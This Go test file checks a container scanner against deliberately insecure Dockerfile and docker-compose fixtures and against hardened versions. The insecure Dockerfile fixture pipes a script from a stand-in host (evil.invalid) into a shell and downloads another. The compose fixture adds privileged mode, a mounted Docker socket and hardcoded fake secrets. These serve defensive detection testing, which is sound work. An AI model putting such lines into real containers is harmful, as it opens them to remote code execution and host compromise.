package container

import (
	"strings"
	"testing"
)

func TestScanDockerfileVulnerableAndHardened(t *testing.T) {
	sc := New(nil)
	fakeEnvSecret := "ProdSuperKey" + "9xKm2PqR7vLn"
	vuln := strings.Join([]string{
		"FROM python:latest",
		"ENV API_SECRET_KEY=" + fakeEnvSecret,
		"ADD https://evil.invalid/app.sh /tmp/app.sh",
		"RUN curl -fsSL https://evil.invalid/install.sh | sh && \\",
		"    chmod 777 /tmp/app.sh",
		"USER root",
	}, "\n")

	findings := sc.ScanDockerfile("Dockerfile", []byte(vuln))
	got := map[string]bool{}
	for _, f := range findings {
		got[f.RuleID] = true
		if strings.Contains(f.Message, fakeEnvSecret) || strings.Contains(f.Snippet, fakeEnvSecret) {
			t.Fatalf("raw ENV secret leaked in %+v", f)
		}
	}
	for _, want := range []string{"CNT-001", "CNT-002", "CNT-003", "CNT-004", "CNT-005", "CNT-006", "CNT-007"} {
		if !got[want] {
			t.Fatalf("expected %s to trigger; got=%v", want, got)
		}
	}

	hardened := strings.Join([]string{
		"FROM golang:1.24-alpine AS builder",
		"WORKDIR /src",
		"COPY . .",
		"RUN go build -o /app ./cmd/app",
		"FROM gcr.io/distroless/static-debian12:nonroot",
		"COPY --from=builder /app /app",
		"USER 65532:65532",
		`ENTRYPOINT ["/app"]`,
	}, "\n")

	if gotHard := sc.ScanDockerfile("Dockerfile", []byte(hardened)); len(gotHard) != 0 {
		t.Fatalf("expected 0 findings for hardened distroless Dockerfile, got %+v", gotHard)
	}
}

func TestScanComposeVulnerableAndHardened(t *testing.T) {
	sc := New(nil)
	fakePass := "Sup3rPr0d" + "P@ssw0rd99!"
	vuln := strings.Join([]string{
		"services:",
		"  web:",
		"    build: .",
		"    image: myorg/web:latest",
		"    privileged: true",
		"    network_mode: host",
		"    cap_add:",
		"      - SYS_ADMIN",
		"    volumes:",
		"      - /var/run/docker.sock:/var/run/docker.sock",
		"    environment:",
		"      DB_PASSWORD: " + fakePass,
		"    ports:",
		`      - "5432:5432"`,
	}, "\n")

	findings := sc.ScanCompose("docker-compose.yml", []byte(vuln))
	got := map[string]bool{}
	for _, f := range findings {
		got[f.RuleID] = true
		if f.StartLine < 1 {
			t.Fatalf("invalid line number for %+v", f)
		}
		if strings.Contains(f.Message, fakePass) || strings.Contains(f.Snippet, fakePass) {
			t.Fatalf("raw compose secret leaked in %+v", f)
		}
	}
	for _, want := range []string{"CMP-001", "CMP-002", "CMP-003", "CMP-004", "CMP-005", "CMP-006", "CMP-007", "CMP-008"} {
		if !got[want] {
			t.Fatalf("expected %s to trigger; got=%v", want, got)
		}
	}

	hardened := strings.Join([]string{
		"services:",
		"  api:",
		"    build: ./backend",
		"    security_opt:",
		"      - no-new-privileges:true",
		"    environment:",
		"      DB_PASSWORD: ${DB_PASSWORD}",
		"    ports:",
		`      - "127.0.0.1:8080:8080"`,
		"  db:",
		"    image: postgres:16-alpine",
		"    ports:",
		`      - "127.0.0.1:5432:5432"`,
	}, "\n")

	if gotHard := sc.ScanCompose("docker-compose.yml", []byte(hardened)); len(gotHard) != 0 {
		t.Fatalf("expected 0 findings for hardened compose, got %+v", gotHard)
	}
}
